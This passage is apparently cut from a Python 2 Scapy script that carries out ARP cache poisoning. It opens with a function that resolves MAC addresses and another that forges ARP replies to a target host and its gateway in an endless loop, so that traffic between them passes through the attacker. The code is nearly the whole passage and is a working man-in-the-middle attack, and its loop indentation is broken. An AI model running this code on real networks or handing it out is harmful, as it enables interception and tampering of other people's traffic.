```
os.kill(os.getpid(), signal.SIGINT)
def get_mac(ip_address):
    responses,unanswered =
    srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_address),
    timeout=2,retry=10)
    # return the MAC address from a response
    for s,r in responses:
        return r[Ether].src
    return None
def poison_target(gateway_ip,gateway_mac,target_ip,target_mac):
    poison_target = ARP()
    poison_target.op = 2
    poison_target.psrc = gateway_ip
    poison_target.pdst = target_ip
    poison_target.hwdst = target_mac
    poison_gateway = ARP()
    poison_gateway.op = 2
    poison_gateway.psrc = target_ip
    poison_gateway.pdst = gateway_ip
    poison_gateway.hwdst = gateway_mac
    print "[*] Beginning the ARP poison. [CTRL-C to stop]"
    while True:
    try:
    send(poison_target)
    send(poison_gateway)
    time.sleep(2)
    except KeyboardInterrupt:
    restore_target(gateway_ip,gateway_mac,target_ip,target_mac)
    print "[*] ARP poison attack finished."
    return
```